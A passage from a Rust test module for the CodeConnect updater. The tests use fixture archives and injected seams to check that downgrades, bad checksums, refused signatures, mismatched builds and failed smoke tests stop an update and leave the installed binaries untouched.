        assert_eq!(style_from_env(false, env(&[])), Style::Ascii);
    }

    /// The downgrade every other check in the updater would walk straight
    /// through: an older release is genuine, correctly signed, and correctly
    /// checksummed.
    #[test]
    fn an_older_release_is_refused_and_the_same_one_is_a_repair() {
        assert!(may_install("0.5.0", "0.4.0").is_ok(), "newer installs");
        assert!(
            may_install("0.4.0", "0.4.0").is_ok(),
            "the same version is the repair path for a mismatched set"
        );

        let refused = may_install("0.3.0", "0.4.0").expect_err("older must be refused");
        assert!(
            refused.contains("0.3.0") && refused.contains("0.4.0"),
            "the refusal has to name both versions: {refused}"
        );

        assert!(
            may_install("0.9.0", "0.10.0").is_err(),
            "ordered by value — as text, `0.10.0` sorts before `0.9.0`"
        );
        assert!(
            may_install("not-a-version", "0.4.0").is_err(),
            "anything that cannot be ordered is refused, never compared as text"
        );
        assert!(may_install("0.5.0", "build unknown").is_err());
    }

    // ---------------------------------------------------- the whole update
    //
    // `run_update_at` against a real filesystem: real checksum arithmetic,
    // real archives built with the system `tar`, real Mach-O headers, real
    // staging and a real directory exchange. Only the five seams in
    // `UpdateDeps` are injected — the network cannot be reached from a test
    // and a Developer ID signature cannot be produced by one, so what these
    // tests prove is that the judgments cannot be skipped, reordered, or
    // applied to the wrong files. The judgments themselves have their own
    // tests.

    use std::cell::RefCell;
    use std::collections::BTreeMap;

    /// A minimal fat header carrying both release architectures: enough for
    /// `is_universal` to read, with the version line riding behind it for the
    /// injected probe. `arm64_only` produces the thin-slice refusal case.
    fn fixture_binary(name: &str, version: &str, build: &str, arm64_only: bool) -> Vec<u8> {
        let mut bytes = fat_header(arm64_only);
        bytes.extend_from_slice(format!("\nSAYS:{name} {version} ({build})\n").as_bytes());
        bytes
    }

    /// A fixture `cc-agent-host`: nothing to ask it, only where it came from.
    fn fixture_host(origin: &str, arm64_only: bool) -> Vec<u8> {
        let mut bytes = fat_header(arm64_only);
        bytes.extend_from_slice(format!("\nFROM:{origin}\n").as_bytes());
        bytes
    }

    fn fat_header(arm64_only: bool) -> Vec<u8> {
        let mut bytes = Vec::new();
        bytes.extend_from_slice(&0xcafe_babe_u32.to_be_bytes());
        let cputypes: &[u32] = if arm64_only {
            &[0x0100_000c]
        } else {
            &[0x0100_000c, 0x0100_0007]
        };
        bytes.extend_from_slice(&(cputypes.len() as u32).to_be_bytes());
        for cputype in cputypes {
            let mut entry = [0u8; 20];
            entry[..4].copy_from_slice(&cputype.to_be_bytes());
            bytes.extend_from_slice(&entry);
        }
        bytes
    }

    /// Write a fixture binary the way a binary exists on disk: executable.
    /// The real pipeline — tar, extraction, `fs::copy`, the exchange — must
    /// carry that bit through, and the probe below refuses a file without it.
    fn place_binary(path: &std::path::Path, bytes: Vec<u8>) {
        use std::os::unix::fs::PermissionsExt;
        std::fs::write(path, bytes).unwrap();
        std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).unwrap();
    }

    /// The `SAYS:` line a fixture binary carries — the injected stand-in for
    /// running `--version`. It reads the file instead of executing it, but
    /// holds the file to what execution would require: a file without the
    /// executable bit "does not run", exactly as `exec` would refuse it.
    fn probe_says(path: &std::path::Path) -> Result<String> {
        line_after(path, "SAYS:")
    }

    fn line_after(path: &std::path::Path, prefix: &str) -> Result<String> {
        use std::os::unix::fs::PermissionsExt;
        let metadata = std::fs::metadata(path).with_context(|| format!("{}", path.display()))?;
        if metadata.permissions().mode() & 0o111 == 0 {
            anyhow::bail!("{} is not executable", path.display());
        }
        let content = std::fs::read(path).with_context(|| format!("{}", path.display()))?;
        let text = String::from_utf8_lossy(&content);
        text.lines()
            .find_map(|line| line.strip_prefix(prefix))
            .map(str::to_string)
            .ok_or_else(|| anyhow::anyhow!("{} does not run", path.display()))
    }

    /// Everything one scenario needs on disk: a root with a live set and a
    /// packaged release with its checksum, addressable by asset URL.
    struct Rig {
        root: PathBuf,
        live: PathBuf,
        body: Vec<u8>,
        by_url: BTreeMap<String, PathBuf>,
        /// What each live binary said before the update — the reference the
        /// smoke-failure fault uses to tell the new file from the old one.
        old_lines: BTreeMap<String, String>,
    }

    /// The rig owns its temporary root; scenarios come and go with `cargo
    /// test` and must not accumulate under the temp directory.
    impl Drop for Rig {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.root);
        }
    }

    /// What one scenario may break, each `None`/`Ok` by default.
    #[derive(Default)]
    struct Faults {
        /// Fail the Nth signature judgment (1-based).
        refuse_signature_call: Option<usize>,
        /// Fail the smoke probe of this binary at its installed path.
        refuse_live_probe_of: Option<&'static str>,
        /// What the daemon restart reports.
        restart: Option<std::result::Result<bool, String>>,
    }

    struct Ran {
        outcome: Result<()>,
        /// Every seam crossing, in order: `fetch`,
        /// `download <url> (max <bytes>)`, `verify <place>/<file>` (macOS),
        /// `authenticate <checksum file>` (Linux),
        /// `probe <place>/<file>`, `restart`.
        events: Vec<String>,
    }

    fn rig(version: &str, live_builds: [&str; 2]) -> Rig {
        // Distinct per rig, not per moment: parallel tests share the pid
        // and can share the millisecond, and two rigs on one root would race
        // each other's update lock and live set.
        static NTH: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
        let root = std::env::temp_dir().join(format!(
            "cc-update-{}-{}-{}",
            std::process::id(),
            protocol::time::now_unix_ms(),
            NTH.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
        ));
        let live = root.join("bin");
        std::fs::create_dir_all(&live).unwrap();
        // The live set: one build id per binary so a scenario can skew them,
        // plus a stranger the update must carry through untouched.
        let mut old_lines = BTreeMap::new();
        for (binary, build) in ["codeconnect", "ccd"].iter().zip(live_builds) {
            place_binary(
                &live.join(binary),
                fixture_binary(binary, env!("CARGO_PKG_VERSION"), build, false),
            );
            old_lines.insert(binary.to_string(), probe_says(&live.join(binary)).unwrap());
        }
        place_binary(&live.join("cc-agent-host"), fixture_host("live", false));
        std::fs::write(live.join("AGENT_HOST_NOTICES"), b"the live host notices").unwrap();
        std::fs::write(live.join("stranger.txt"), b"not ours to judge").unwrap();

        let fixtures = root.join("fixtures");
        let dir = fixtures.join(format!("codeconnect-{version}"));
        std::fs::create_dir_all(&dir).unwrap();
        for binary in ["codeconnect", "ccd"] {
            place_binary(
                &dir.join(binary),
                fixture_binary(binary, version, "bbbbbbbbbbbb", false),
            );
        }
        std::fs::write(dir.join("LICENSE"), b"the licence").unwrap();
        place_binary(&dir.join("cc-agent-host"), fixture_host("release", false));
        std::fs::write(dir.join("AGENT_HOST_NOTICES"), b"the release host notices").unwrap();

        let mut by_url = BTreeMap::new();
        let mut listed = Vec::new();
        for archive in [Archive::Core, Archive::AgentHost] {
            package(&fixtures, version, archive);
            for name in [
                archive.name(version),
                archive.checksum_name(version),
                #[cfg(target_os = "linux")]
                archive.signature_name(version),
            ] {
                let url = format!("https://release.invalid/{name}");
                by_url.insert(url.clone(), fixtures.join(&name));
                let size = std::fs::metadata(fixtures.join(&name)).unwrap().len();
                listed.push(format!(
                    r#"{{"name":"{name}","browser_download_url":"{url}","size":{size}}}"#
                ));
            }
        }
        let body = format!(
            r#"{{"tag_name":"v{version}","assets":[{}]}}"#,
            listed.join(",")
        )
        .into_bytes();

        Rig {
            root,
            live,
            body,
            by_url,
            old_lines,
        }
    }

    fn run(rig: &Rig, faults: Faults) -> Ran {
        run_entry(rig, faults, run_update_at)
    }

    /// One scenario through `entry`: `codeconnect update`, or
    /// `codeconnect install-staged`.
    fn run_entry(
        rig: &Rig,
        faults: Faults,
        entry: impl Fn(&std::path::Path, &UpdateDeps) -> Result<()>,
    ) -> Ran {
        let events: RefCell<Vec<String>> = RefCell::new(Vec::new());
        let signature_calls = RefCell::new(0usize);

        let fetch = || {
            events.borrow_mut().push("fetch".to_string());
            Ok(rig.body.clone())
        };
        let download = |url: &str, into: &std::path::Path, max: u64| {
            // The ceiling is part of the contract — a caller passing the
            // wrong bound would download with the wrong protection, so it is
            // recorded for the assertions, not discarded.
            events
                .borrow_mut()
                .push(format!("download {url} (max {max})"));
            let from = rig
                .by_url
                .get(url)
                .ok_or_else(|| anyhow::anyhow!("no such asset: {url}"))?;
            std::fs::copy(from, into).map(|_| ()).map_err(Into::into)
        };
        #[cfg(target_os = "macos")]
        let verify = |path: &std::path::Path| {
            let call = {
                let mut count = signature_calls.borrow_mut();
                *count += 1;
                *count
            };
            let name = path.file_name().unwrap().to_string_lossy().into_owned();
            let place = if path.parent() == Some(rig.live.as_path()) {
                "live"
            } else {
                "staged"
            };
            events.borrow_mut().push(format!("verify {place}/{name}"));
            if faults.refuse_signature_call == Some(call) {
                anyhow::bail!("{name} is not signed by CodeConnect");
            }
            Ok(())
        };
        #[cfg(target_os = "linux")]
        let verify_checksum = |checksum: &std::path::Path, _signature: &std::path::Path| {
            let call = {
                let mut count = signature_calls.borrow_mut();
                *count += 1;
                *count
            };
            let name = checksum.file_name().unwrap().to_string_lossy().into_owned();
            events.borrow_mut().push(format!("authenticate {name}"));
            if faults.refuse_signature_call == Some(call) {
                anyhow::bail!("{name} is not signed by CodeConnect's release key");
            }
            Ok(())
        };
        let probe = |path: &std::path::Path| {
            let name = path.file_name().unwrap().to_string_lossy().into_owned();
            let place = if path.parent() == Some(rig.live.as_path()) {
                "live"
            } else {
                "staged"
            };
            events.borrow_mut().push(format!("probe {place}/{name}"));
            if place == "live" && faults.refuse_live_probe_of == Some(name.as_str()) {
                // Refuses only the *new* file at the live path — the smoke
                // test after the exchange — never the pre-update reading of
                // the old set, which is told apart by the exact line the rig
                // recorded before the update began.
                let is_the_old_file =
                    probe_says(path).is_ok_and(|says| Some(&says) == rig.old_lines.get(&name));
                if !is_the_old_file {
                    anyhow::bail!("{name} does not run here");
                }
            }
            probe_says(path)
        };
        let restart = || {
            events.borrow_mut().push("restart".to_string());
            match &faults.restart {
                None => Ok(true),
                Some(Ok(loaded)) => Ok(*loaded),
                Some(Err(why)) => Err(anyhow::anyhow!("{why}")),
            }
        };

        let deps = UpdateDeps {
            fetch_release: &fetch,
            download: &download,
            #[cfg(target_os = "macos")]
            verify_signature: &verify,
            #[cfg(target_os = "linux")]
            verify_checksum: &verify_checksum,
            probe_version: &probe,
            restart_daemon: &restart,
        };
        let outcome = entry(&rig.root, &deps);
        Ran {
            outcome,
            events: events.into_inner(),
        }
    }

    fn snapshot(dir: &std::path::Path) -> BTreeMap<String, Vec<u8>> {
        std::fs::read_dir(dir)
            .unwrap()
            .map(|entry| {
                let entry = entry.unwrap();
                (
                    entry.file_name().to_string_lossy().into_owned(),
                    std::fs::read(entry.path()).unwrap(),
                )
            })
            .collect()
    }

    /// The version this test binary was compiled as — the "running" version
    /// every scenario is judged against.
    fn running() -> String {
        env!("CARGO_PKG_VERSION").to_string()
    }

    fn newer() -> String {
        let (major, minor, patch) = installed_version();
        format!("{major}.{minor}.{patch}", patch = patch + 1,)
    }

    /// **Where the app installed the binaries, `codeconnect update` stands aside**
    /// before it asks anything, takes a lock or moves a file.
    #[test]
    fn an_app_install_is_left_to_the_app_to_update() {
        let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
        std::fs::write(
            fixture.live.join(INSTALLED_BY_APP),
            "/Applications/CodeConnect.app\n",
        )
        .unwrap();
        let before = snapshot(&fixture.live);
        let ran = run(&fixture, Faults::default());
        assert_eq!(
            ran.outcome.map_err(|why| why.to_string()).unwrap_err(),
            format!(
                "CodeConnect.app keeps these up to date; update the app. If you removed \
                 CodeConnect.app, delete {}.",
                fixture.live.join(INSTALLED_BY_APP).display()
            )
        );
        assert!(ran.events.is_empty(), "nothing was asked: {:?}", ran.events);
        assert_eq!(snapshot(&fixture.live), before, "the live set is untouched");
        assert!(
            !update_lock_path(&fixture.root).exists(),
            "no lock was taken"
        );
    }

    #[test]
    fn a_downgrade_is_refused_before_a_byte_is_downloaded() {
        let fixture = rig("0.0.1", ["aaaaaaaaaaaa"; 2]);
        let before = snapshot(&fixture.live);
        let ran = run(&fixture, Faults::default());
        assert!(ran.outcome.is_err());
        assert_eq!(
            ran.events,
            vec!["fetch".to_string()],
            "asking what the latest release is came first and nothing followed it"
        );
        assert_eq!(snapshot(&fixture.live), before, "the live set is untouched");
    }

    #[test]
    fn a_current_set_downloads_nothing() {
        let fixture = rig(&running(), ["aaaaaaaaaaaa"; 2]);
        let before = snapshot(&fixture.live);
        let ran = run(&fixture, Faults::default());
        assert!(ran.outcome.is_ok(), "{:?}", ran.outcome);
        assert!(
            !ran.events.iter().any(|event| event.starts_with("download")),
            "nothing to do means nothing fetched: {:?}",
            ran.events
        );
        assert!(!ran.events.contains(&"restart".to_string()));
        assert_eq!(snapshot(&fixture.live), before);
    }

    #[test]
    fn an_equal_version_skew_is_repaired_not_blessed() {
        // Same version, two binaries from two builds: the state a release
        // never produced, repaired by reinstalling the release.
        let fixture = rig(&running(), ["aaaaaaaaaaaa", "cccccccccccc"]);
        let ran = run(&fixture, Faults::default());
        assert!(ran.outcome.is_ok(), "{:?}", ran.outcome);
        for binary in ["codeconnect", "ccd"] {
            assert_eq!(
                probe_says(&fixture.live.join(binary)).unwrap(),
                format!("{binary} {} (bbbbbbbbbbbb)", running()),
                "the skewed set was replaced by the release, each binary its own"
            );
        }
    }

    #[test]
    fn a_wrong_checksum_stops_the_install_with_the_live_set_untouched() {
        let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
        let checksum = fixture
            .root
            .join("fixtures")
            .join(Archive::Core.checksum_name(&newer()));
        let name = Archive::Core.name(&newer());
        std::fs::write(checksum, format!("{}  {name}\n", "ab".repeat(32))).unwrap();

        let before = snapshot(&fixture.live);
        let ran = run(&fixture, Faults::default());
        assert!(ran.outcome.is_err());
        assert!(!ran.events.iter().any(|event| event == "restart"));
        assert!(
            !ran.events.iter().any(|event| event.starts_with("verify")),
            "a mismatched archive is never handed to the signature judge"
        );
        assert_eq!(snapshot(&fixture.live), before);
    }

    #[test]
    fn an_archive_with_a_directory_member_is_refused_whole() {
        let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
        // Repackage the same tree the wrong way: naming the directory writes
        // a directory member the validator refuses.
        let fixtures = fixture.root.join("fixtures");
        let archive_name = Archive::Core.name(&newer());
        let status = std::process::Command::new("tar")
            .current_dir(&fixtures)
            .arg("-czf")
            .arg(&archive_name)
            .arg(format!("codeconnect-{}", newer()))
            .status()
            .unwrap();
        assert!(status.success());
        let digest = crate::update_install::digest_of(&fixtures.join(&archive_name)).unwrap();
        let hex: String = digest.iter().map(|byte| format!("{byte:02x}")).collect();
        std::fs::write(
            fixtures.join(Archive::Core.checksum_name(&newer())),
            format!("{hex}  {archive_name}\n"),
        )
        .unwrap();

        let before = snapshot(&fixture.live);
        let ran = run(&fixture, Faults::default());
        assert!(ran.outcome.is_err());
        assert!(!ran.events.iter().any(|event| event.starts_with("verify")));
        assert_eq!(snapshot(&fixture.live), before);
    }

    #[cfg(target_os = "macos")]
    #[test]
    fn a_refused_signature_on_any_of_the_three_stops_everything() {
        for call in 1..=3 {
            let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
            let before = snapshot(&fixture.live);
            let ran = run(
                &fixture,
                Faults {
                    refuse_signature_call: Some(call),
                    ..Faults::default()
                },
            );
            assert!(ran.outcome.is_err(), "call {call} refused");
            assert!(!ran.events.contains(&"restart".to_string()));
            assert_eq!(
                snapshot(&fixture.live),
                before,
                "refusal on signature {call} left the live set untouched"
            );
        }
    }

    #[cfg(target_os = "macos")]
    #[test]
    fn a_thin_binary_in_the_archive_is_refused() {
        let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
        // Rebuild the archive with one thin slice — signed, versioned, and
        // still not installable.
        let fixtures = fixture.root.join("fixtures");
        let dir = fixtures.join(format!("codeconnect-{}", newer()));
        place_binary(
            &dir.join("ccd"),
            fixture_binary("ccd", &newer(), "bbbbbbbbbbbb", true),
        );
        repackage(&fixture, &newer());

        let before = snapshot(&fixture.live);
        let ran = run(&fixture, Faults::default());
        assert!(ran.outcome.is_err());
        assert_eq!(snapshot(&fixture.live), before);
    }

    #[test]
    fn an_archive_whose_binaries_mix_builds_is_refused() {
        let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
        let fixtures = fixture.root.join("fixtures");
        let dir = fixtures.join(format!("codeconnect-{}", newer()));
        place_binary(
            &dir.join("ccd"),
            fixture_binary("ccd", &newer(), "dddddddddddd", false),
        );
        repackage(&fixture, &newer());

        let before = snapshot(&fixture.live);
        let ran = run(&fixture, Faults::default());
        let refused = ran.outcome.unwrap_err().to_string();
        assert!(refused.contains("mixes builds"), "{refused}");
        assert_eq!(snapshot(&fixture.live), before);
    }

    #[test]
    fn a_binary_reporting_the_wrong_version_is_refused() {
        let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
        let fixtures = fixture.root.join("fixtures");
        let dir = fixtures.join(format!("codeconnect-{}", newer()));
        place_binary(
            &dir.join("codeconnect"),
            fixture_binary("codeconnect", "9.9.9", "bbbbbbbbbbbb", false),
        );
        repackage(&fixture, &newer());

        let before = snapshot(&fixture.live);
        let ran = run(&fixture, Faults::default());
        assert!(ran.outcome.is_err());
        assert_eq!(snapshot(&fixture.live), before);
    }

    /// Rebuild the fixture archives and checksums after a scenario edited the
    /// tree — the same packaging the rig itself uses. The sizes the release
    /// listing states are the originals; every edit here keeps them small.
    fn repackage(fixture: &Rig, version: &str) {
        let fixtures = fixture.root.join("fixtures");
        for archive in [Archive::Core, Archive::AgentHost] {
            package(&fixtures, version, archive);
        }
    }

    /// Package one archive from `fixtures/codeconnect-<version>/`, naming each
    /// member as the release workflow does, and write its checksum.
    fn package(fixtures: &std::path::Path, version: &str, archive: Archive) {
        let name = archive.name(version);
        let status = std::process::Command::new("tar")
            .current_dir(fixtures)
            .arg("-czf")
            .arg(&name)
            .args(crate::update_release::expected_members(version, archive))
            .status()
            .unwrap();
        assert!(status.success(), "tar packages the fixture");
        let digest = crate::update_install::digest_of(&fixtures.join(&name)).unwrap();
        let hex: String = digest.iter().map(|byte| format!("{byte:02x}")).collect();
        std::fs::write(
            fixtures.join(archive.checksum_name(version)),
            format!("{hex}  {name}\n"),
        )
        .unwrap();
        // Judged by the injected judge, never by the release key.
        #[cfg(target_os = "linux")]
        std::fs::write(fixtures.join(archive.signature_name(version)), b"signed").unwrap();
    }

    #[cfg(target_os = "macos")]
    #[test]
    fn a_successful_update_downloads_verifies_exchanges_and_only_then_restarts() {
        let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
        let ran = run(&fixture, Faults::default());
        assert!(ran.outcome.is_ok(), "{:?}", ran.outcome);

        // Exactly the four assets the release named, each under the ceiling
        // that protects its kind of file — nothing else, nothing unbounded.
        let downloads: Vec<&String> = ran
            .events
            .iter()
            .filter(|event| event.starts_with("download"))
            .collect();
        let core = Archive::Core.name(&newer());
        let host = Archive::AgentHost.name(&newer());
        let max = crate::update_release::MAX_ARCHIVE_BYTES;
        assert_eq!(
            downloads,
            vec![
                &format!("download https://release.invalid/{core} (max {max})"),
                &format!("download https://release.invalid/{core}.sha256 (max 4096)"),
                &format!("download https://release.invalid/{host} (max {max})"),
                &format!("download https://release.invalid/{host}.sha256 (max 4096)"),
            ]
        );

        // The signature judgment landed on the three unpacked candidates —
        // each exactly once, never on a live path, never on the same file
        // twice while another goes unjudged.
        let verifies: Vec<&String> = ran
            .events
            .iter()
            .filter(|event| event.starts_with("verify"))
            .collect();
        assert_eq!(
            verifies,
            vec![
                "verify staged/codeconnect",
                "verify staged/ccd",
                "verify staged/cc-agent-host"
            ]
        );
        // And per binary, judged before it is ever run: running first would
        // execute downloaded code whose signature nobody has looked at.
        for (binary, run) in [
            ("codeconnect", "probe staged/codeconnect"),
            ("ccd", "probe staged/ccd"),
        ] {
            let judged = ran
                .events
                .iter()
                .position(|event| event == &format!("verify staged/{binary}"))
                .unwrap();
            let executed = ran
                .events
                .iter()
                .position(|event| event == run)
                .unwrap_or_else(|| panic!("{run} missing from {:?}", ran.events));
            assert!(judged < executed, "{binary} was judged before `{run}`");
        }

        // Every judgment before the smoke test, the smoke test on every
        // installed path, the restart dead last. The *last* probe of each
        // live path is the smoke test — the first is the pre-update reading
        // of the old set.
        let last = |needle: &str| {
            ran.events
                .iter()
                .rposition(|event| event == needle)
                .unwrap_or_else(|| panic!("{needle} missing from {:?}", ran.events))
        };
        let last_verify = ran
            .events
            .iter()
            .rposition(|event| event.starts_with("verify"))
            .unwrap();
        for smoke in ["probe live/codeconnect", "probe live/ccd"] {
            let smoke_at = last(smoke);
            assert!(
                last_verify < smoke_at,
                "every signature judged before `{smoke}`"
            );
            assert!(smoke_at < last("restart"), "restart waits for `{smoke}`");
        }
        assert_eq!(ran.events.last().map(String::as_str), Some("restart"));

        let after = snapshot(&fixture.live);
        for binary in ["codeconnect", "ccd"] {
            assert_eq!(
                probe_says(&fixture.live.join(binary)).unwrap(),
                format!("{binary} {} (bbbbbbbbbbbb)", newer()),
                "the file installed under this name is this binary, not a copy \
                 of another that happens to share the build"
            );
        }
        assert_eq!(
            line_after(&fixture.live.join("cc-agent-host"), "FROM:").unwrap(),
            "release",
            "the release's agent host replaced the one installed before"
        );
        assert_eq!(after["AGENT_HOST_NOTICES"], b"the release host notices");
        assert_eq!(
            after["stranger.txt"], b"not ours to judge",
            "a file the release does not ship survives the exchange"
        );
        assert!(
            !crate::update_install::staging_dir(&fixture.root).exists(),
            "nothing left behind"
        );
        assert!(!fixture.root.join("update.work").exists());
    }

    #[test]
    fn a_smoke_failure_of_any_binary_restores_the_previous_set_and_never_restarts() {
        for binary in ["codeconnect", "ccd"] {
            let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
            let before = snapshot(&fixture.live);
            let ran = run(
                &fixture,
                Faults {
                    refuse_live_probe_of: Some(binary),
                    ..Faults::default()
                },
            );
            let said = ran.outcome.unwrap_err().to_string();
            assert!(said.contains("put back"), "{binary}: {said}");
            assert!(!ran.events.contains(&"restart".to_string()));
            assert_eq!(
                snapshot(&fixture.live),
                before,
                "{binary} failing its smoke test restored the previous set byte for byte"
            );
        }
    }

    #[test]
    fn a_failed_restart_keeps_the_installed_set_and_says_so() {
        let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
        let ran = run(
            &fixture,
            Faults {
                restart: Some(Err("launchd said no".to_string())),
                ..Faults::default()
            },
        );
        let said = ran.outcome.unwrap_err().to_string();
        assert!(said.contains("restart"), "{said}");
        for binary in ["codeconnect", "ccd"] {
            assert_eq!(
                probe_says(&fixture.live.join(binary)).unwrap(),
                format!("{binary} {} (bbbbbbbbbbbb)", newer()),
                "the proven install stays installed; only the restart failed"
            );
        }
    }

    // ------------------------------------------------------- the agent host

    #[cfg(target_os = "macos")]
    #[test]
    fn a_thin_agent_host_in_the_release_is_refused() {
        let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
        let dir = fixture
            .root
            .join("fixtures")
            .join(format!("codeconnect-{}", newer()));
        place_binary(&dir.join("cc-agent-host"), fixture_host("release", true));
        repackage(&fixture, &newer());

        let before = snapshot(&fixture.live);
        let ran = run(&fixture, Faults::default());
        assert!(ran.outcome.is_err());
        assert_eq!(snapshot(&fixture.live), before);
    }

    /// A release without the agent host's archive is refused before anything
    /// is downloaded: installing its binaries alone would leave no Claude run.
    #[test]
    fn a_release_without_its_agent_host_is_refused_before_any_download() {
        let mut fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
        let missing = Archive::AgentHost.name(&newer());
        let mut release: serde_json::Value = serde_json::from_slice(&fixture.body).unwrap();
        release["assets"]
            .as_array_mut()
            .unwrap()
            .retain(|asset| !asset["name"].as_str().unwrap().starts_with(&missing));
        fixture.body = serde_json::to_vec(&release).unwrap();

        let before = snapshot(&fixture.live);
        let ran = run(&fixture, Faults::default());
        let said = ran.outcome.unwrap_err().to_string();
        assert!(said.contains(&missing), "{said}");
        assert!(!ran.events.iter().any(|event| event.starts_with("download")));
        assert_eq!(snapshot(&fixture.live), before);
    }

    // ------------------------------------------------------------- Linux

    /// A refused signature over any archive's checksum stops the update
    /// before that checksum is read, with nothing changed: the refusal is the
    /// signature's even when the checksum itself is also wrong.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_refused_checksum_signature_on_any_archive_stops_everything() {
        for call in 1..=2 {
            let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
            let archive = [Archive::Core, Archive::AgentHost][call - 1];
            let name = archive.name(&newer());
            std::fs::write(
                fixture
                    .root
                    .join("fixtures")
                    .join(archive.checksum_name(&newer())),
                format!("{}  {name}\n", "ab".repeat(32)),
            )
            .unwrap();
            let before = snapshot(&fixture.live);
            let ran = run(
                &fixture,
                Faults {
                    refuse_signature_call: Some(call),
                    ..Faults::default()
                },
            );
            let said = ran.outcome.unwrap_err().to_string();
            assert!(said.contains("release key"), "call {call}: {said}");
            assert!(!ran.events.contains(&"restart".to_string()));
            // Nothing from the refused archive ran. The core archive is
            // judged and its binaries probed before the agent host's archive is
            // fetched, so a refused agent host signature comes after those.
            // Nothing runs the agent host; that it stays out of `bin` is the
            // snapshot.
            if let Some(from_refused) = ["probe staged/"].get(call - 1) {
                assert!(
                    !ran.events
                        .iter()
                        .any(|event| event.starts_with(from_refused)),
                    "call {call}: {:?}",
                    ran.events
                );
            }
            assert_eq!(snapshot(&fixture.live), before);
        }
    }

    /// Each archive's checksum is authenticated, with its signature fetched
    /// under its own small ceiling, before anything from that archive runs; the
    /// smoke test comes after every judgment and the restart after it.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_linux_update_authenticates_each_checksum_before_anything_from_it_runs() {
        let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
        let ran = run(&fixture, Faults::default());
        assert!(ran.outcome.is_ok(), "{:?}", ran.outcome);

        let core = Archive::Core.name(&newer());
        let host = Archive::AgentHost.name(&newer());
        let max = crate::update_release::MAX_ARCHIVE_BYTES;
        let downloads: Vec<&String> = ran
            .events
            .iter()
            .filter(|event| event.starts_with("download"))
            .collect();
        assert_eq!(
            downloads,
            vec![
                &format!("download https://release.invalid/{core} (max {max})"),
                &format!("download https://release.invalid/{core}.sha256 (max 4096)"),
                &format!("download https://release.invalid/{core}.sha256.sig (max 64)"),
                &format!("download https://release.invalid/{host} (max {max})"),
                &format!("download https://release.invalid/{host}.sha256 (max 4096)"),
                &format!("download https://release.invalid/{host}.sha256.sig (max 64)"),
            ]
        );
        let at = |needle: &str| {
            ran.events
                .iter()
                .position(|event| event == needle)
                .unwrap_or_else(|| panic!("{needle} missing from {:?}", ran.events))
        };
        let core_judged = at(&format!("authenticate {core}.sha256"));
        let host_judged = at(&format!("authenticate {host}.sha256"));
        for run in ["probe staged/codeconnect", "probe staged/ccd"] {
            assert!(
                core_judged < at(run),
                "the core checksum was judged before `{run}`"
            );
        }
        assert!(!ran.events.iter().any(|event| event.starts_with("verify")));

        let last = |needle: &str| {
            ran.events
                .iter()
                .rposition(|event| event == needle)
                .unwrap()
        };
        for smoke in ["probe live/codeconnect", "probe live/ccd"] {
            assert!(host_judged < last(smoke), "every judgment before `{smoke}`");
            assert!(last(smoke) < last("restart"), "restart waits for `{smoke}`");
        }
        assert_eq!(ran.events.last().map(String::as_str), Some("restart"));
        for binary in ["codeconnect", "ccd"] {
            assert_eq!(
                probe_says(&fixture.live.join(binary)).unwrap(),
                format!("{binary} {} (bbbbbbbbbbbb)", newer())
            );
        }
        assert_eq!(
            line_after(&fixture.live.join("cc-agent-host"), "FROM:").unwrap(),
            "release"
        );
        assert_eq!(
            snapshot(&fixture.live)["AGENT_HOST_NOTICES"],
            b"the release host notices"
        );
    }

    /// What the installer hands over is not what Linux installs: the release's
    /// own binaries are, proven by its signed checksum.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_linux_install_takes_the_release_binaries_not_the_handed_over_ones() {
        let fixture = rig(&running(), ["aaaaaaaaaaaa"; 2]);
        std::fs::remove_dir_all(&fixture.live).unwrap();
        let unpacked_copy = fixture.root.join("handed-over");
        std::fs::create_dir_all(&unpacked_copy).unwrap();
        for binary in ["codeconnect", "ccd"] {
            place_binary(
                &unpacked_copy.join(binary),
                fixture_binary(binary, &running(), "dddddddddddd", false),
            );
        }
        let ran = run_entry(&fixture, Faults::default(), |root, deps| {
            install_staged_at(root, &unpacked_copy, &running(), deps)
        });
        assert!(ran.outcome.is_ok(), "{:?}", ran.outcome);
        for binary in ["codeconnect", "ccd"] {
            assert_eq!(
                probe_says(&fixture.live.join(binary)).unwrap(),
                format!("{binary} {} (bbbbbbbbbbbb)", running()),
                "the release's {binary} is installed, not the one handed over"
            );
        }
        assert!(ran.events.iter().any(
            |event| event == &format!("authenticate {}.sha256", Archive::Core.name(&running()))
        ));
    }

    // ------------------------------------------------------ session start

    // ------------------------------------------------- the website installer

    /// Run `install-staged` against the release binaries the rig unpacked, as
    /// the installer hands them over.
    fn install_staged(fixture: &Rig, faults: Faults) -> Ran {
        let from = fixture
            .root
            .join("fixtures")
            .join(format!("codeconnect-{}", running()));
        run_entry(fixture, faults, |root, deps| {
            install_staged_at(root, &from, &running(), deps)
        })
    }

    /// A first install: no `bin` at all. The binaries come from the
    /// installer's directory, the agent host from the same release, and the
    /// whole set lands in one exchange, proven before the daemon is touched.
    #[test]
    fn a_first_install_lands_the_binaries_and_their_agent_host_together() {
        let fixture = rig(&running(), ["aaaaaaaaaaaa"; 2]);
        std::fs::remove_dir_all(&fixture.live).unwrap();

        let ran = install_staged(&fixture, Faults::default());
        assert!(ran.outcome.is_ok(), "{:?}", ran.outcome);
        let mut installed: Vec<String> = snapshot(&fixture.live).into_keys().collect();
        installed.sort();
        assert_eq!(
            installed,
            [
                "AGENT_HOST_NOTICES",
                "LICENSE",
                "cc-agent-host",
                "ccd",
                "codeconnect"
            ]
        );
